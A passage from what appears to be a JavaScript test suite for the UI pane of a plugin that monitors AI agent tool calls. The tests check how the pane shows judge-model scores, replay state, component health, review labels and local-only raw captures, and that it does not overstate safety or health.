  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.events.events = [
    { id: 'capture', session_id: 's', tool: 'read', tool_call_id: 'private-call-id', source: 'proxy', execution: 'not_intercepted', scores: [scoreFixture('live', 'qev', 0, { would_flag: false }), scoreFixture('replay', 'lite', 0.9, { would_flag: true })], detail: 'Verbose provider capture caveat', reviewable: true, inspectable: true },
    { id: 'native-id', session_id: 's', tool: 'write', source: 'hermes', execution: 'tool_returned', reviewable: false, detail: 'Native lifecycle caveat' },
  ];
  const tree = h.draw(), text = visibleText(tree);
  assert.match(text, /Live · QEV 0 · Would not flag · provisional/);
  assert.match(text, /Replay · D3 Lite 0.9 · Would flag · provisional/);
  assert.doesNotMatch(text, /Live · D3 Lite|Replay · QEV|Lite 0 · QEV 0.9/);
  assert.match(text, /Observed only — not stopped/);
  assert.match(text, /Tool returned · effects unverified/);
  assert.doesNotMatch(text, /Verbose provider capture caveat|Native lifecycle caveat|private-call-id|native-id/);
  const rows = h.nodes(tree).filter(n => n.type === 'article');
  assert.equal(rows.length, 2);
  const details = h.nodes(rows[0]).find(n => n.type === 'details');
  assert.ok(details);
  details.props.open = true;
  const technical = h.nodes(details).find(n => n.type === 'details'
    && [n.props.children].flat().find(child => child?.type === 'summary')?.props?.children === 'Technical details');
  technical.props.open = true;
  assert.match(visibleText(details), /Verbose provider capture caveat/);
  assert.match(visibleText(details), /private-call-id/);
  assert.match(visibleText(rows[0]), /Inspect raw capture/);
  assert.match(visibleText(rows[0]), /Label it afterwards · labels change nothing that already ran/, 'post-hoc wording at the label row');
  assert.ok(h.nodes(rows[0]).some(n => isButton(n, 'Expected')), 'reviewable captures get the shared label row');
  assert.match(visibleText(details), /Threshold: 0.88 · provisional/);
  assert.match(visibleText(details), /Scored: /);
  assert.equal(h.nodes(rows[1]).some(n => isButton(n, 'Expected')), false, 'native lifecycle rows are not reviewable');
  assert.doesNotMatch(text, /% *safe|Safe\b|safety/i);
});

test('missing score provenance is unknown, failures are not verdicts, and replay attempts are not collapsed', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = [
    { id: 'legacy', session_id: 's', source: 'proxy', lite_score: 0.12, qev_score: 0.95, reviewable: false },
    { id: 'unknown', session_id: 's', source: 'proxy', reviewable: false, scores: [scoreFixture('live', null, 0.3, { model: null }), scoreFixture('replay', null, null, { model: { label: 'QEV' }, error: true, would_flag: false, threshold: null, time: null })] },
    { id: 'attempts', session_id: 's', source: 'replay', reviewable: false, scores: [scoreFixture('replay', 'qev', 0.2, { would_flag: false }), scoreFixture('replay', 'qev', 0.9, { would_flag: true }), scoreFixture('replay', 'lite', 0.1, { error: true, would_flag: false })] },
  ];
  const rows = h.nodes(h.draw()).filter(n => n.type === 'article');
  assert.match(visibleText(rows[0]), /Unknown model · score provenance unavailable/);
  assert.doesNotMatch(visibleText(rows[0]), /Lite|QEV|0.12|0.95/);
  assert.match(visibleText(rows[1]), /Live · Unknown model 0.3 · Flag unknown · provisional/);
  assert.match(visibleText(rows[1]), /Replay · Unknown model — · Score failed · provisional/);
  assert.doesNotMatch(visibleText(rows[1]), /Live · D3 Lite|Replay · QEV|Would not flag/);
  assert.match(visibleText(rows[2]), /Replay · QEV 0.2 · Would not flag/);
  assert.match(visibleText(rows[2]), /Replay · QEV 0.9 · Would flag/);
  assert.match(visibleText(rows[2]), /Replay · D3 Lite — · Score failed/);
  const details = h.nodes(rows[1]).find(n => n.type === 'details'); details.props.open = true;
  const technical = h.nodes(details).find(n => n.type === 'details'
    && [n.props.children].flat().find(child => child?.type === 'summary')?.props?.children === 'Technical details');
  technical.props.open = true;
  assert.match(visibleText(details), /Threshold: Unknown · provisional · Scored: Unknown/);
});

test('scope controls and replay evaluator fit a narrow rail without hiding global replay scope', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.replay = { ...h.data.replay, state: 'failed', exit_code: 7, detail: 'long-unbroken-diagnostic'.repeat(12) };
  const tree = h.draw(), nodes = h.nodes(tree);
  assert.ok(nodes.some(n => n.type === 'h3' && n.props.children === 'Replay'));
  assert.ok(nodes.some(n => n.type === 'h3' && n.props.children === 'Activity'));
  const panel = nodes.find(n => n.props?.['aria-label'] === 'Security');
  assert.equal(panel.props.style.overflowWrap, 'anywhere');
  const select = nodes.find(n => n.type === 'select');
  assert.equal(select.props.style.maxWidth, '100%');
  const button = replayButton(h, tree);
  assert.equal(button.props.style.whiteSpace, 'normal');
  assert.match(visibleText(tree), /Manual · all sessions/);
  assert.match(visibleText(tree), /does not change the live judge/);
  assert.match(visibleText(tree), /does not execute captured tools/);
  assert.match(visibleText(tree), /exit 7/);
  assert.match(visibleText(tree), /long-unbroken-diagnostic/);
});

test('execution states and request-qualified groups preserve distinct IDs without detector correlation claims', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const base = { session_id: 's', turn_id: 'turn', tool_call_id: 'call', source: 'hermes', reviewable: false };
  h.data.events.events = ['blocked', 'cancelled', 'error', 'tool_returned', 'proposed', 'unknown'].map((execution, i) => ({ ...base, id: String(i), api_request_id: `request-${i}`, execution }));
  h.data.events.events.push({ ...base, id: 'legacy', api_request_id: 'request-legacy', execution: 'tool_returned', status: 'error' });
  const tree = h.draw(), rows = h.nodes(tree).filter(n => n.type === 'article');
  assert.equal(rows.length, 7);
  const text = visibleText(tree);
  for (const label of ['Blocked · not executed', 'Cancelled · effects unknown', 'Error · effects unknown', 'Tool returned · effects unverified', 'Proposed', 'Execution unknown']) assert.ok(text.includes(label), label);
  assert.match(visibleText(rows.at(-1)), /Error · effects unknown/);
  const details = h.nodes(rows[0]).find(n => n.type === 'details'); details.props.open = true;
  for (const label of ['Session: s', 'Turn: turn', 'Tool call: call', 'API request: request-0']) assert.ok(visibleText(details).includes(label));
  assert.equal(h.c.activityRows([{ ...base, id: 'legacy', execution: 'not_confirmed' }], 's', false, false)[0].execution, 'Proposed');
});

test('returning to owner A after B cannot revive an in-flight A query or inspect', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const tree = h.draw();
  let resolveQuery, resolveInspect;
  h.ctx.rest = path => new Promise(done => { if (path === '/inspect') resolveInspect = done; else resolveQuery = done; });
  const query = h.queries[0].queryFn();
  const inspect = h.nodes(tree).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  h.values.focusedSessionOwner = { connectionId: 'B', profile: 'default' };
  h.draw();
  h.values.focusedSessionOwner = { connectionId: 'local', profile: 'default' };
  h.draw();
  resolveQuery(h.data.status); resolveInspect({ content: 'ABA RAW' });
  await assert.rejects(query, /scope/i); await inspect;
  assert.doesNotMatch(JSON.stringify(h.draw()), /ABA RAW/);
});

test('review counts prefer unique events and preserve explicit unknown instead of label history', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.counts = { reviewed_events: 2, label_events: 9 };
  const counts = () => h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Capture counts');
  assert.match(visibleText(counts()), /2 Reviews/);
  assert.doesNotMatch(visibleText(counts()), /9/);
  h.data.status.counts.reviewed_events = null;
  assert.match(visibleText(counts()), /Unknown Reviews/);
  assert.doesNotMatch(visibleText(counts()), /—|0/);
  h.data.events.unassociated_count = null;
  assert.match(visibleText(h.draw()), /Unknown.*scope notes/);
  h.data.status.counts.traffic_captures = 0;
  assert.match(visibleText(counts()), /0 Judge captures/);
});

test('store health stays distinct from actual live judge identity and replay choice', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.subsystems = { activity: { healthy: true, detail: 'Activity ready' }, review: { healthy: false, detail: 'Review damaged' }, replay: { healthy: true, detail: 'Replay records ready' } };
  h.data.status.judge = { state: 'available', model: { id: 'qev', label: 'QEV', model_file_sha256: 'a'.repeat(64), native_template_sha256: 'b'.repeat(64) }, threshold: 0.88, detail: 'Verified backend identity' };
  const tree = chooseReplay(h, 'lite'), text = visibleText(openFold(tree));
  for (const label of ['Storage', '2 healthy']) assert.ok(text.includes(label), label);
  assert.match(text, /Review records\s+Unavailable/);
  assert.ok(h.nodes(tree).some(n => n.props['aria-label'] === 'Review records: Unavailable'));
  assert.doesNotMatch(text, /Activity records: Healthy|Replay records: Healthy/);
  assert.doesNotMatch(text, /QEV: Healthy|QEV model healthy/, 'record-store health never reads as model health');
  assert.equal(replaySelector(h, tree).props.value, 'lite');
  const diagnostics = h.nodes(tree).filter(n => n.type === 'details' && visibleText(n).includes('Diagnostics')).at(-1); // the inner list
  openAll(diagnostics);
  assert.match(visibleText(diagnostics), /Verified backend identity/);
  for (const label of ['Activity records: Healthy', 'Review records: Unavailable', 'Replay records: Healthy', 'Review damaged']) assert.ok(visibleText(diagnostics).includes(label), label);
  assert.match(visibleText(diagnostics), /0.88.*provisional/i);
  const order = label => h.nodes(tree).findIndex(n => n.props?.['aria-label'] === label);
  assert.ok(order('Replay controls') < order('Findings'), 'Details summary (Replay) comes before findings and activity');
  assert.ok(h.nodes(tree).findIndex(n => n.type === 'h3' && n.props.children === 'Replay') < h.nodes(tree).findIndex(n => n.type === 'article'));
});

test('the judge layer never inherits healthy record-store claims and goes unknown when the overview is stale', () => {
  // Model identity rules are the backend's (tests/test_overview.py); the pane shows its word and goes unknown when stale.
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.subsystems = { replay: { healthy: true }, activity: { healthy: true }, review: { healthy: true } };
  const judgeRow = () => h.nodes(h.draw()).find(n => String(n.props?.['aria-label'] || '').startsWith('Judge: '));
  h.data.overview = { ...overviewFixture(), layers: sixLayers.map(l => l.id === 'judge' ? { ...l, state: 'unknown', word: 'Unknown model' } : l) };
  assert.equal(judgeRow().props['aria-label'], 'Judge: Unknown model');
  h.data.overview = { ...overviewFixture({ observed_at: Date.now() / 1000 - 600 }), layers: sixLayers };
  assert.equal(judgeRow(), undefined, 'a stale overview shows no layer words');
  assert.doesNotMatch(visibleText(h.draw()), /D3 Lite · Ready/);
});

test('raw response cap and truncation are explicit, malformed resource schemas are contained', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.ctx.rest = async () => ({ truncated: true, content: 'x'.repeat(300000) });
  await h.nodes(h.draw()).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  const tree = h.draw();
  assert.match(JSON.stringify(tree), /truncated/i);
  const raw = h.nodes(tree).find(n => n.type === 'pre').props.children;
  assert.ok(Buffer.byteLength(raw) <= 256 * 1024);
  h.data.events = { events: 'invalid' };
  assert.doesNotThrow(() => h.draw());
  h.ctx.rest = async () => ({ events: 'invalid', private: 'DO NOT ECHO' });
  await assert.rejects(h.queries.find(q => q.queryKey.at(-1) === 'events').queryFn(), /Invalid events response/);
});

test('raw display retains full below-limit serialized response and bounds multibyte truncation', () => {
  const c = load();
  const capture = { content: '' };
  capture.content = 'x'.repeat(256 * 1024 - 1 - Buffer.byteLength(JSON.stringify(capture, null, 2)));
  assert.equal(c.rawView(capture).content, JSON.stringify(capture, null, 2));
  assert.equal(c.rawView(capture).truncated, false);
  const large = c.rawView({ content: '😀'.repeat(100000) });
  assert.ok(Buffer.byteLength(large.content) <= 256 * 1024);
  assert.equal(large.truncated, true);
});

test('cached activity error disables buttons and stale callbacks, clears raw and discards late inspection', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const button = (tree, label) => h.nodes(tree).find(n => isButton(n, label));
  let tree = h.draw();
  const oldReview = button(tree, 'Expected')?.props.onClick;
  const oldInspect = button(tree, 'Inspect raw capture').props.onClick;
  await oldInspect(); assert.match(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
  let resolve;
  h.ctx.rest = () => new Promise(done => { resolve = done; });
  const pending = oldInspect();
  h.errors.events = new Error('offline'); tree = h.draw();
  assert.equal(button(tree, 'Expected').props.disabled, true);
  assert.equal(button(tree, 'Inspect raw capture').props.disabled, true);
  await oldReview(); await oldInspect();
  resolve({ content: 'LATE SECRET' }); await pending;
  assert.doesNotMatch(JSON.stringify(h.draw()), /LOCAL RAW SECRET|LATE SECRET/);
  delete h.errors.events;
  assert.doesNotMatch(JSON.stringify(h.draw()), /LOCAL RAW SECRET|LATE SECRET/);
});

test('subsystem failures independently gate review and replay, not observation or raw inspection', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.subsystems = { review: { healthy: false, detail: 'Review unavailable' }, replay: { healthy: false, detail: 'Replay records unavailable' } };
  h.data.status.counts = { reviewed_events: null, label_events: 9 };
  const tree = h.draw(), buttons = h.nodes(tree).filter(n => isAnyButton(n));
  assert.match(visibleText(tree), /Observing/);
  assert.equal(buttons.find(n => childText(n) === 'Expected').props.disabled, true);
  assert.equal(buttons.find(n => n.props.children === 'Replay pending captures').props.disabled, true);
  assert.equal(buttons.find(n => childText(n) === 'Inspect raw capture').props.disabled, false);
  for (const b of buttons.filter(n => ['Expected', 'Replay pending captures'].includes(childText(n)))) await b.props.onClick();
  assert.equal(h.calls.length, 0);
  assert.equal(h.c.coverageView(h.data.status, null).healthy, true);
});

test('stale status, resource failures and current capabilities reject retained callbacks', async () => {
  for (const failure of ['status-stale', 'status-error', 'events-unhealthy', 'activity-unhealthy', 'replay-error', 'review-unhealthy', 'inspect-disabled']) {
    const h = harness(); h.c.plugin.register(h.ctx);
    chooseReplay(h, 'qev');
    const retained = h.nodes(h.draw()).filter(n => isAnyButton(n) && ['Expected', 'Inspect raw capture', 'Replay pending captures'].includes(childText(n)));
    if (failure === 'status-stale') h.data.status.observed_at = 0;
    if (failure === 'status-error') h.errors.status = new Error('offline');
    if (failure === 'events-unhealthy') h.data.events.subsystems = { activity: { healthy: false } };
    if (failure === 'activity-unhealthy') h.data.status.subsystems = { activity: { healthy: false } };
    if (failure === 'review-unhealthy') h.data.status.subsystems = { review: { healthy: false } };
    if (failure === 'replay-error') h.errors.replay = new Error('offline');
    if (failure === 'inspect-disabled') h.data.events.events[0].inspectable = false;
    h.draw();
    const blocked = failure.startsWith('status') ? retained : retained.filter(n => failure === 'replay-error' ? n.props.children === 'Replay pending captures' : failure === 'review-unhealthy' ? childText(n) === 'Expected' : failure === 'inspect-disabled' ? childText(n) === 'Inspect raw capture' : n.props.children !== 'Replay pending captures');
    for (const b of blocked) await b.props.onClick();
    assert.equal(h.calls.length, 0, failure);
  }
});

test('inspection is an explicit capability independent of reviewability', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = [{ id: 'native', session_id: 's', reviewable: false, inspectable: true }, { id: 'review', session_id: 's', reviewable: true }];
  const articles = h.nodes(h.draw()).filter(n => n.type === 'article');
  assert.ok(h.nodes(articles[0]).some(n => childText(n) === 'Inspect raw capture'));
  assert.equal(h.nodes(articles[1]).some(n => childText(n) === 'Inspect raw capture'), false);
});

test('health groups use icon headings and compact aligned component states while full names remain in diagnostics', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.observation = { state: 'not_covered' };
  h.data.status.components = [
    { id: 'proxy_glm', label: 'GLM observation proxy', healthy: false },
    { id: 'decision', label: 'Local decision model', healthy: false },
    { id: 'store', label: 'Private capture store', healthy: true },
  ];
  const tree = h.draw();
  for (const [group, icon] of [['Route unconfirmed', 'git-branch'], ['Storage', 'database']]) {
    const element = h.nodes(tree).find(n => n.props['aria-label'] === group);
    assert.ok(h.nodes(element).some(n => n.type === 'Codicon' && n.props.name === icon && n.props['aria-hidden'] === true), group);
  }
  for (const [name, shortName] of [['GLM observation proxy', 'GLM proxy'], ['Local decision model', 'Decision model']]) {
    const row = h.nodes(tree).find(n => n.props['aria-label'] === `${name}: Unavailable`);
    assert.ok(row, name);
    assert.equal(row.props.style.display, 'grid');
    assert.equal(row.props.style.gridTemplateColumns, 'minmax(0, 1fr) auto');
    assert.match(visibleText(row), new RegExp(shortName));
    const cue = h.nodes(row).find(n => n.props['data-state-cue'] === 'Unavailable');
    assert.equal(cue.props.style.background, 'var(--ui-yellow)');
  }
  const storage = h.nodes(tree).find(n => n.props['aria-label'] === 'Storage');
  assert.match(visibleText(storage), /1 healthy/);
  const diagnostics = h.nodes(tree).find(n => n.type === 'details' && visibleText(n) === 'Diagnostics');
  diagnostics.props.open = true;
  assert.match(visibleText(diagnostics), /GLM observation proxy: Unavailable/);
  assert.match(visibleText(diagnostics), /Local decision model: Unavailable/);
});

test('health summary counts healthy components and keeps every component state and detail in diagnostics', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.components = [
    { id: 'decision', label: 'Local decision model', healthy: true, detail: 'Decision diagnostic' },
    { id: 'capture', label: 'Observation adapter', healthy: false, detail: 'Adapter diagnostic' },
    { id: 'store', label: 'Private capture store', healthy: true, detail: 'Store diagnostic' },
  ];
  const tree = h.draw(), text = visibleText(openFold(tree));
  const health = h.nodes(tree).find(n => n.props['aria-label'] === 'Health summary');
  assert.ok(health);
  assert.match(visibleText(health), /1 healthy/);
  assert.match(text, /Capture adapter\s+Unavailable/);
  assert.doesNotMatch(text, /Local decision model: Healthy|Private capture store: Healthy|diagnostic/);
  const diagnostics = h.nodes(tree).find(n => n.type === 'details' && visibleText(n) === 'Diagnostics');
  diagnostics.props.open = true;
  for (const label of ['Local decision model: Healthy', 'Observation adapter: Unavailable', 'Private capture store: Healthy', 'Decision diagnostic', 'Adapter diagnostic', 'Store diagnostic']) assert.ok(visibleText(diagnostics).includes(label), label);
});

test('only fresh observing or degraded route evidence separates the other proxy without changing coverage', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.components = [
    { id: 'proxy_glm', label: 'GLM observation proxy', healthy: true },
    { id: 'proxy_local', label: 'Local observation proxy', healthy: false },
    { id: 'decision', label: 'Local decision model', healthy: true },
    { id: 'capture', label: 'Observation adapter', healthy: true },
  ];
  const group = (tree, label) => h.nodes(tree).find(n => n.props['aria-label'] === label);
  h.data.status.observation = { state: 'observing', provider: 'safeagents-glm' };
  let tree = h.draw();
  assert.match(visibleText(group(tree, 'Observed route')), /3 healthy/);
  assert.doesNotMatch(visibleText(group(tree, 'Observed route')), /Unavailable/);
  assert.match(visibleText(group(tree, 'Other route')), /Local proxy\s+Unavailable/);
  assert.equal(h.c.coverageView(h.data.status, null).label, 'Observing');
  h.data.status.observation = { state: 'degraded', provider: 'safeagents-local' };
  tree = h.draw();
  assert.match(visibleText(group(tree, 'Observed route')), /Local proxy\s+Unavailable/);
  assert.match(visibleText(group(tree, 'Other route')), /1 healthy/);
  assert.equal(h.c.coverageView(h.data.status, null).label, 'Degraded');
  for (const state of ['unknown', 'not_covered']) {
    h.data.status.observation = { state, provider: 'safeagents-glm', detail: 'Last-recorded only' };
    tree = h.draw();
    assert.equal(group(tree, 'Observed route'), undefined);
    assert.equal(group(tree, 'Other route'), undefined);
    assert.match(visibleText(group(tree, 'Route unconfirmed')), /Local proxy\s+Unavailable/);
  }
  for (const provider of [null, 'unrecognized-provider', 'constructor', '__proto__']) {
    h.data.status.observation = { state: 'degraded', provider };
    assert.ok(group(h.draw(), 'Route unconfirmed'), String(provider));
  }
  h.data.status.observation = { state: 'observing', provider: 'safeagents-glm' };
  h.data.status.observed_at = 0;
  tree = h.draw();
  assert.equal(group(tree, 'Observed route'), undefined);
  assert.ok(group(tree, 'Route unconfirmed'));
});

test('missing, stale and failed health reads remain distinct without healthy counts or invented routes', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.observation = { state: 'observing', provider: 'safeagents-glm' };
  h.data.status.components = [{ id: 'proxy_glm', label: 'GLM observation proxy', healthy: true, detail: 'TCP only' }];
  const healthText = tree => visibleText(h.nodes(tree).find(n => n.props['aria-label'] === 'Health summary'));
  let tree = h.draw();
  assert.match(healthText(tree), /Capture adapter\s+Unknown/);
  assert.match(healthText(tree), /Private captures\s+Unknown/);
  assert.match(healthText(tree), /Review records\s+Unknown/);
  assert.match(healthText(tree), /Other route.*Local proxy\s+Unknown/);
  h.data.status.observed_at = 0;
  tree = h.draw();
  assert.match(healthText(tree), /GLM proxy\s+Unknown \(stale\)/);
  assert.doesNotMatch(healthText(tree), /healthy|Observed route|Other route/);
  const diagnostics = h.nodes(tree).find(n => n.type === 'details' && visibleText(n) === 'Diagnostics');
  diagnostics.props.open = true;
  assert.match(visibleText(diagnostics), /GLM observation proxy: Unknown \(stale\).*Last recorded: Healthy.*TCP only/);
  h.errors.status = new Error('offline');
  tree = h.draw();
  assert.match(healthText(tree), /GLM proxy\s+Unknown \(request failed\)/);
  assert.doesNotMatch(healthText(tree), /healthy|Observed route|Other route/);
});

test('only native-only lifecycle rows omit score absence while capture provenance and real failures stay visible', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = [
    { id: 'native', source: 'hermes', session_id: 's', reviewable: false, scores: [], execution: 'tool_returned' },
    { id: 'capture', source: 'safeagents', session_id: 's', reviewable: false, scores: [] },
    { id: 'replay', source: 'replay', session_id: 's', reviewable: false },
    { id: 'legacy', source: 'hermes', session_id: 's', reviewable: false, lite_score: null },
    { id: 'failure', source: 'hermes', session_id: 's', reviewable: false, scores: [scoreFixture('live', 'qev', null, { error: true })] },
    { id: 'mixed-native', source: 'hermes', session_id: 's', turn_id: 't', tool_call_id: 'c', reviewable: false },
    { id: 'mixed-capture', source: 'safeagents', session_id: 's', turn_id: 't', tool_call_id: 'c', reviewable: false },
  ];
  const rows = h.nodes(h.draw()).filter(n => n.type === 'article');
  assert.doesNotMatch(visibleText(rows[0]), /No model scores|score provenance/);
  assert.match(visibleText(rows[1]), /No model scores recorded/);
  assert.match(visibleText(rows[2]), /No model scores recorded/);
  assert.match(visibleText(rows[3]), /Unknown model · score provenance unavailable/);
  assert.match(visibleText(rows[4]), /Score failed/);
  assert.match(visibleText(rows[5]), /No model scores recorded/);
  assert.equal(rows.length, 6, 'only explicit session/turn/tool/request keys group events');
});

test('source labels describe native, capture and replay evidence without asserting correlation', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = ['hermes', 'safeagents', 'proxy', 'replay', 'future-source', null, 'constructor', '__proto__'].map((source, i) => ({ id: String(i), session_id: 's', source, reviewable: false }));
  const rows = h.nodes(h.draw()).filter(n => n.type === 'article');
  for (const [index, label] of ['Hermes lifecycle', 'SafeAgents', 'Proxy capture', 'Replay', 'future-source', 'Source unknown', 'constructor', '__proto__'].entries()) assert.ok(visibleText(rows[index]).includes(label), label);
  assert.equal(h.c.sourceLabel('safeagents'), 'SafeAgents', 'Journal detections and private captures share this source; do not imply a capture exists.');
  assert.equal(rows.length, 8);
  assert.doesNotMatch(visibleText(rows), /correlated|matched|protected|approved/i);
});

test('Activity owns its accessible scope controls and truthfully names events without a session', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  let tree = h.draw(), nodes = h.nodes(tree);
  const activityHeadings = nodes.filter(n => n.type === 'h3' && /Activity/.test(n.props.children));
  assert.deepEqual(activityHeadings.map(n => n.props.children), ['Activity']);
  const selector = nodes.find(n => n.type === 'select' && n.props['aria-label'] === 'Activity scope');
  assert.ok(selector);
  assert.ok(nodes.indexOf(activityHeadings[0]) < nodes.indexOf(selector));
  assert.ok(nodes.indexOf(selector) < nodes.findIndex(n => n.type === 'article'));
  assert.match(visibleText(tree), /2 events without a session · scope notes/);
  assert.doesNotMatch(visibleText(nodes.find(n => n.type === 'details' && visibleText(n).includes('scope notes'))), /unassociated/i);
  selector.props.onChange({ target: { value: 'all' } });
  tree = h.draw();
  assert.equal(h.nodes(tree).find(n => n.props['aria-label'] === 'Activity scope').props.value, 'all');
  const notes = h.nodes(tree).find(n => n.type === 'details' && visibleText(n).includes('scope notes')); notes.props.open = true;
  assert.match(visibleText(notes), /Events without a session appear in All sessions only/);
});

test('expanded event identifiers and recorded status use wrapping definition values without truncation', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const long = 'unbroken-identifier-'.repeat(18);
  h.data.events.events = [{ id: `event-${long}`, session_id: 's', turn_id: `turn-${long}`, tool_call_id: `call-${long}`, api_request_id: `request-${long}`, status: 'completed', source: 'hermes', reviewable: false }];
  const row = h.nodes(h.draw()).find(n => n.type === 'article');
  const details = h.nodes(row).find(n => n.type === 'details'); details.props.open = true;
  assert.equal(h.nodes(details).filter(n => n.type === 'details').length, 1, 'one technical fold, no nested toggle');
  const lists = h.nodes(details).filter(n => n.type === 'dl');
  assert.ok(lists.length);
  const values = lists.flatMap(list => h.nodes(list).filter(n => n.type === 'dd'));
  for (const value of ['s', `event-${long}`, `turn-${long}`, `call-${long}`, `request-${long}`, 'completed']) {
    const node = values.find(n => n.props.children === value);
    assert.ok(node, value);
    assert.equal(node.props.style.overflowWrap, 'anywhere');
    assert.equal(node.props.style.userSelect, 'text');
    assert.equal(node.props.style.textOverflow, undefined);
    assert.equal(node.props.style.overflow, undefined);
  }
  for (const label of ['Session:', 'Turn:', 'Tool call:', 'API request:', 'Recorded status:', 'Event ID:']) assert.ok(h.nodes(details).some(n => n.type === 'dt' && n.props.children === label), label);
});

test('selected post-hoc labels have a persistent visual distinction without claiming approval', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  for (const selected of ['authorized', 'unwanted', 'insufficient-context']) {
    h.data.events.events[0].human_label = selected;
    const row = h.nodes(h.draw()).find(n => n.type === 'article');
    const buttons = h.nodes(row).filter(n => isAnyButton(n) && typeof n.props['aria-pressed'] === 'boolean');
    const active = buttons.find(n => n.props['aria-pressed']);
    assert.ok(active);
    assert.match(active.props.style.border || '', /var\(--ui-accent\)/);
    assert.match(active.props.style.background || '', /var\(--ui-accent\)/);
    assert.equal(active.props.style.fontWeight, 600);
    assert.ok(buttons.filter(n => !n.props['aria-pressed']).every(n => n.props.style.background !== active.props.style.background));
    assert.match(JSON.stringify(row), /labels change nothing that already ran/);
    assert.doesNotMatch(JSON.stringify(row), /Approved|Allow tool|Block tool/);
  }
});

test('raw capture is an opt-in local-only padded monospace surface that hides and clears on filters', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  assert.equal(h.nodes(h.draw()).some(n => n.type === 'pre'), false);
  await h.nodes(h.draw()).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  let tree = h.draw();
  const surface = h.nodes(tree).find(n => n.props['aria-label'] === 'Local-only raw capture');
  assert.ok(surface);
  assert.match(JSON.stringify(surface), /Raw capture · local-only display/);
  const raw = h.nodes(surface).find(n => n.type === 'pre');
  assert.match(raw.props.style.border || '', /var\(--ui-stroke-secondary\)/);
  assert.ok(raw.props.style.padding);
  assert.match(raw.props.style.fontFamily || '', /monospace/);
  assert.equal(raw.props.style.whiteSpace, 'pre-wrap');
  assert.equal(raw.props.style.overflowWrap, 'anywhere');
  h.nodes(surface).find(n => childText(n) === 'Hide raw capture').props.onClick();
  assert.doesNotMatch(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
  await h.nodes(h.draw()).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
  assert.doesNotMatch(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
  await h.nodes(h.draw()).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  h.nodes(h.draw()).find(n => n.type === 'input').props.onChange({ target: { checked: true } });
  assert.doesNotMatch(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
});

test('review and inspection failures stay with the exact event while Replay errors stay beside Replay', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = ['one', 'two'].map(id => ({ id, session_id: 's', turn_id: 't', tool_call_id: 'c', source: 'safeagents', reviewable: true, inspectable: true }));
  chooseReplay(h, 'lite');
  const event = id => h.nodes(h.draw()).find(n => n.props['data-event-id'] === id);
  const action = (id, text) => h.nodes(event(id)).find(n => isButton(n, text));
  assert.ok(event('one'), 'exact event owns its details and actions, even in a grouped call');
  h.ctx.rest = async (path, options) => {
    h.calls.push({ path, options });
    if (options?.body?.id === 'one' || path === '/replay') throw new Error('rejected fixture');
    return { success: true };
  };
  await action('one', 'Expected').props.onClick();
  assert.match(JSON.stringify(event('one')), /Review failed: rejected fixture/);
  assert.doesNotMatch(JSON.stringify(event('two')), /Review failed/);
  await action('one', 'Inspect raw capture').props.onClick();
  assert.match(JSON.stringify(event('one')), /Review failed: rejected fixture/);
  assert.match(JSON.stringify(event('one')), /Inspect failed: rejected fixture/);
  assert.equal(action('two', 'Expected').props.disabled, false);
  await action('two', 'Expected').props.onClick();
  assert.doesNotMatch(JSON.stringify(event('two')), /failed/);
  await replayButton(h).props.onClick();
  const tree = h.draw();
  const replay = h.nodes(tree).find(n => n.props['aria-label'] === 'Replay controls');
  assert.ok(replay);
  assert.match(visibleText(replay), /Replay start failed: rejected fixture/);
  assert.doesNotMatch(visibleText(replay), /Review failed|Inspect failed/);
  assert.doesNotMatch(JSON.stringify(event('one')), /Replay start failed/);
  assert.match(JSON.stringify(event('one')), /Review failed.*Inspect failed/);
  assert.equal(replayButton(h).props.disabled, false, 'failure does not disable retry');
});

test('completed action errors clear on Activity filters, owner changes and pane close without reviving', async () => {
  for (const change of ['sessions', 'verification', 'owner', 'close']) {
    const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
    h.ctx.rest = async () => { throw new Error('PRIVATE ACTION FAILURE'); };
    for (const name of ['Expected', 'Inspect raw capture', 'Replay pending captures']) await h.nodes(h.draw()).find(n => isButton(n, name)).props.onClick();
    assert.match(JSON.stringify(h.draw()), /PRIVATE ACTION FAILURE/);
    if (change === 'sessions') h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
    if (change === 'verification') h.nodes(h.draw()).find(n => n.type === 'input').props.onChange({ target: { checked: true } });
    if (change === 'owner') h.values.focusedSessionOwner = { connectionId: 'B', profile: 'default' };
    if (change === 'close') h.close();
